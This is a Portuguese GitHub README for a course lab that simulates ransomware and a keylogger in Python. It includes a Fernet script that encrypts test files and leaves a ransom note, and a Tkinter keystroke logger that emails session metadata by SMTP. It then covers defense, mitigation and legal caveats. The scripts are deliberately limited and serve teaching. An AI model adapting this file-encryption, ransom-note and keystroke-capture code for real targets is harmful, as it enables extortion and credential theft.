<div align="center">
<h1>Ransomware e Keylogger: entendendo ameaças para se proteger</h1>
<a><img src="https://www.santander.pt/images/logo-santander.svg" alt="logo-santander" /></a>
<a><img src="https://assets.dio.me/VTgUqMiPAIgvsFdSvgSnVAB5lrqnNxY_N8h8LknnQys/f:webp/q:80/w:120/L2Fzc2V0cy9kaW9tZS9sb2dvLWZ1bGwuc3Zn" alt="logo-santander" /></a>
</div>

# Simulação Educacional de Ransomware e Keylogger com Python

## 🗎 Descrição

Este projeto foi desenvolvido como parte do desafio prático do curso **Cibersegurança do Zero à Prática** (Santander, plataforma DIO). O objetivo é compreender, de forma educacional e em ambiente controlado, como ransomware e keyloggers funcionam, quais vulnerabilidades exploram e, principalmente, como detectá-los, mitigá-los e prevenir seus impactos.

## ⫶☰ Sumário
- [Objetivos](#objetivos)
- [Ambiente de Testes](#ambiente)
- [Ransomware](#ransomware)
- [Keylogger](#keylogger)
- [Reflexão sobre Defesa](#defesa)
- [Mitigação](#mitigacao)
- [Aprendizados](#aprendizados)
- [Aviso Legal](#aviso-legal)

<a id="objetivos"></a>
## 𖣠 Objetivos

Ao concluir este projeto, o objetivo é:

- Compreender o funcionamento prático de ransomware e keyloggers;
- Identificar como esses malwares exploram vulnerabilidades e brechas humanas;
- Programar scripts simples em Python em ambiente controlado;
- Refletir sobre estratégias de defesa e prevenção;
- Documentar os experimentos e utilizar o GitHub como portfólio técnico.

<a id="ambiente"></a>
## ⚛︎ Ambiente de Testes
- **Sistema operacional:** Ubuntu 26.10
- **Versão do Python:** 3.15.2 
- **Máquina virtual / isolamento:** VirtualBox 7.2.22

> Todos os testes devem ser realizados em máquinas virtuais isoladas, sem conexão com sistemas de terceiros.

<a id="ransomware"></a>
## 🔒︎ Ransomware 
Ransomware é um tipo de malware que sequestra dados, geralmente criptografando arquivos da vítima, e exige pagamento para restaurá-los. 

```python

from pathlib import Path
from cryptography.fernet import Fernet

PASTA = Path("laboratorio_ransomware")
PASTA.mkdir(exist_ok=True)

CHAVE_FILE = Path("chave.key")

# Criar arquivos de teste
for i in range(1, 4):
    arquivo = PASTA / f"documento_{i}.txt"
    if not arquivo.exists():
        arquivo.write_text(
            f"Conteudo confidencial de teste {i}",
            encoding="utf-8"
        )

# Gerar ou carregar chave
if CHAVE_FILE.exists():
    chave = CHAVE_FILE.read_bytes()
else:
    chave = Fernet.generate_key()
    CHAVE_FILE.write_bytes(chave)

fernet = Fernet(chave)

def criptografar():
    for arquivo in PASTA.glob("*.txt"):
        if arquivo.name == "LEIA-ME.txt":
            continue

        conteudo = arquivo.read_bytes()
        criptografado = fernet.encrypt(conteudo)

        destino = arquivo.with_suffix(".enc")
        destino.write_bytes(criptografado)

        print(f"[+] Criptografado: {arquivo.name}")

    mensagem = """
    SIMULACAO DE RANSOMWARE

    Seus arquivos de teste foram criptografados.

    Este e um laboratorio educacional.
    Nenhum pagamento e necessario.

    Utilize a chave local para recuperar os arquivos.
    """

    (PASTA / "LEIA-ME.txt").write_text(
        mensagem, encoding="utf-8"
    )

    print("[+] Mensagem de resgate criada.")

def descriptografar():
    for arquivo in PASTA.glob("*.enc"):
        conteudo = arquivo.read_bytes()
        original = fernet.decrypt(conteudo)

        destino = arquivo.with_suffix(".recuperado.txt")
        destino.write_bytes(original)

        print(f"[+] Recuperado: {destino.name}")

while True:
    print("\n=== RANSOMWARE SIMULADO ===")
    print("1 - Criptografar")
    print("2 - Descriptografar")
    print("3 - Sair")

    opcao = input("Escolha: ")

    if opcao == "1":
        criptografar()
    elif opcao == "2":
        descriptografar()
    elif opcao == "3":
        break
    else:
        print("Opcao invalida.")
```

<a id="keylogger"></a>
## ⌨ Keylogger 
Keylogger é um programa que registra as teclas digitadas pelo usuário. 

```python

import tkinter as tk
from datetime import datetime
from pathlib import Path
from email.message import EmailMessage
import smtplib
import os

LOG = Path("teclas.txt")
total_teclas = 0
inicio = datetime.now()

def registrar_tecla(event):
    global total_teclas

    total_teclas += 1

    horario = datetime.now().strftime("%H:%M:%S")
    tecla = event.keysym

    with LOG.open("a", encoding="utf-8") as arquivo:
        arquivo.write(f"[{horario}] {tecla}\n")

    contador.config(text=f"Eventos registrados: {total_teclas}")

def enviar_relatorio():
    # Envia somente metadados da sessão,
    # nunca o conteúdo das teclas capturadas.
    remetente = os.getenv("EMAIL_REMETENTE")
    destinatario = os.getenv("EMAIL_DESTINATARIO")
    senha = os.getenv("EMAIL_SENHA")

    if not all([remetente, destinatario, senha]):
        print("[!] Configuração de e-mail ausente.")
        return

    mensagem = EmailMessage()
    mensagem["Subject"] = "Relatorio do laboratorio"
    mensagem["From"] = remetente
    mensagem["To"] = destinatario

    mensagem.set_content(
        f"Inicio: {inicio}\n"
        f"Fim: {datetime.now()}\n"
        f"Eventos registrados: {total_teclas}\n"
        "Nenhuma tecla foi enviada."
    )

    with smtplib.SMTP_SSL("smtp.gmail.com", 465) as servidor:
        servidor.login(remetente, senha)
        servidor.send_message(mensagem)

    print("[+] Relatorio enviado.")

def finalizar():
    janela.destroy()

janela = tk.Tk()
janela.title("Keylogger Educacional")
janela.geometry("450x250")

tk.Label(
    janela,
    text="Laboratorio de captura de teclado",
    font=("Arial", 14)
).pack(pady=10)

tk.Label(
    janela,
    text="A captura ocorre somente nesta janela."
).pack()

entrada = tk.Entry(janela, width=45)
entrada.pack(pady=15)

entrada.bind("<Key>", registrar_tecla)

contador = tk.Label(
    janela,
    text="Eventos registrados: 0"
)
contador.pack(pady=5)

tk.Button(
    janela,
    text="Encerrar sessão",
    command=lambda: (enviar_relatorio(), finalizar())
).pack(pady=15)

janela.protocol("WM_DELETE_WINDOW", finalizar)

janela.mainloop()
```

<a id="defesa"></a>
## 🛡 Reflexão sobre Defesa

Ao longo deste projeto, ficou claro que nenhuma medida isolada é suficiente contra ransomware e keyloggers. Ambos exploram uma combinação de falhas técnicas e comportamentais, e a defesa eficaz depende de camadas que se complementam: prevenir a entrada do malware, detectar sua atividade, limitar o dano e recuperar os dados com rapidez.

**Prevenção na origem.** A maioria das infecções começa com engenharia social, como anexos maliciosos, links falsos ou programas baixados de fontes duvidosas. Por isso, a conscientização do usuário é tão importante quanto qualquer ferramenta técnica. Desconfiar de mensagens que pedem urgência, verificar o remetente antes de abrir arquivos e baixar software somente de fontes oficiais reduzem muito a chance de execução inicial. Manter sistema operacional e aplicativos atualizados também fecha brechas que seriam exploradas sem nenhum contato humano.

**Detecção.** Antivírus tradicionais dependem de assinaturas, o que é insuficiente contra variantes novas. Soluções EDR complementam essa lacuna ao observar comportamento: um processo que altera centenas de arquivos em poucos segundos, ou que tenta se registrar para iniciar com o sistema, é um sinal de alerta mesmo que seu código seja desconhecido. Já um keylogger costuma ser mais difícil de notar, e a detecção depende de auditar processos em execução, extensões de navegador e padrões de acesso a arquivos de log.

**Contenção.** O firewall tem papel importante na limitação da exfiltração de dados. Um keylogger que tenta enviar registros a um servidor externo pode ser bloqueado se o tráfego de saída não for liberado de forma indiscriminada. Já o sandboxing permite executar arquivos suspeitos em um ambiente isolado antes de confiar neles, o que é especialmente útil para anexos e programas de origem incerta. O princípio do menor privilégio também limita o alcance do malware: um usuário sem permissão de administrador dificilmente consegue alterar arquivos do sistema ou se instalar como serviço.

**Recuperação.** No caso do ransomware, o que determina o tamanho do prejuízo é a existência de cópias de segurança recentes, isoladas da rede e testadas. A estratégia 3-2-1 (três cópias, em dois tipos de mídia, sendo uma fora do local) é um bom ponto de partida, mas só funciona de fato se a restauração tiver sido testada antes do incidente. Um backup que nunca foi restaurado é uma promessa não verificada.

**Reflexão final.** O aprendizado mais importante deste projeto é que segurança não é um produto que se instala e esquece, mas um processo contínuo que combina tecnologia, processos e comportamento humano. Entender como esses malwares funcionam, mesmo que apenas em nível conceitual e em ambiente controlado, torna mais claro o que deve ser monitorado, protegido e ensinado às pessoas ao redor.

<a id="mitigacao"></a>
## 🛡 Mitigação

Ransomware e keyloggers exploram falhas técnicas e comportamentais. As medidas abaixo reduzem esse risco.

### 1. Prevenção contra ransomware
- Manter sistemas e softwares atualizados com patches de segurança.
- Manter backups offline ou imutáveis e testar a restauração regularmente.
- Usar controle de acesso por privilégios mínimos e autenticação multifator.
- Monitorar criação e alteração em massa de arquivos.

### 2. Prevenção contra keyloggers
- Usar antivírus/EDR com detecção comportamental.
- Verificar softwares instalados e extensões de navegador.
- Usar gerenciadores de senha e autenticação multifator, para que o roubo de digitação tenha impacto limitado.
- Evitar instalar programas de fontes não confiáveis.

### 3. Monitoramento e resposta
- Centralizar logs e configurar alertas para comportamentos anormais.
- Ter um plano de resposta a incidentes documentado e testado.

<a id="aprendizados"></a>
## 🕮 Aprendizados

- **Ransomware:** Entendi que o ransomware atua mais como um sequestro de dados do que como uma simples infecção. Ele percorre arquivos, aplica criptografia e deixa uma mensagem exigindo pagamento. O ponto central é que o dano depende menos da técnica de criptografia e mais de ter ou não uma cópia de segurança recente e isolada.

- **Keylogger:** Percebi que um keylogger pode capturar senhas, mensagens e dados pessoais sem que o usuário note nada de anormal. Isso mostrou que a autenticação baseada apenas em senha é frágil, e que o uso de autenticação multifator limita o valor de uma senha roubada.

- **Defesa em camadas:** Nenhuma ferramenta isolada protege totalmente contra essas ameaças. Antivírus e EDR detectam comportamentos suspeitos, o firewall controla a saída de dados, o backup permite a recuperação e a conscientização do usuário reduz a chance de execução inicial. A combinação dessas camadas é o que realmente aumenta a resiliência.

- **Vulnerabilidades humanas:** Muitos ataques começam com engenharia social, como anexos maliciosos, links falsos ou downloads de fontes não confiáveis. Aprendi que a tecnologia sozinha não basta, e que hábitos simples, como desconfiar de mensagens urgentes, fazem diferença real.

- **Visão ofensiva e defensiva:** Ao reproduzir o comportamento desses malwares em ambiente controlado, entendi melhor quais sinais deixam nos sistemas, como alterações em massa de arquivos, processos incomuns e tráfego de saída inesperado. Conhecer a perspectiva do atacante tornou mais claro o que monitorar e como responder a incidentes.

- **Ambiente controlado e ética:** Trabalhar com máquinas virtuais isoladas, snapshots e dados de teste reforçou a importância de cuidados básicos em laboratórios de segurança. Testar apenas no que é próprio ou autorizado é um princípio que levo para qualquer prática futura.

<a id="aviso-legal"></a>
## ⚠ Aviso Legal

Este projeto tem **finalidade exclusivamente educacional**, voltada ao estudo de segurança da informação e à conscientização sobre ameaças digitais.

- Todos os testes foram realizados em **ambiente isolado e controlado** (máquinas virtuais próprias, sem conexão com sistemas de terceiros).
- O acesso não autorizado a dispositivos e sistemas é **crime** no Brasil, conforme o **Art. 154-A do Código Penal** (Lei nº 12.737/2012, com as alterações da Lei nº 14.155/2021).
- O autor **não se responsabiliza** por qualquer uso indevido do conteúdo deste repositório.

Ao utilizar este material, você declara estar ciente e de acordo com os termos acima.
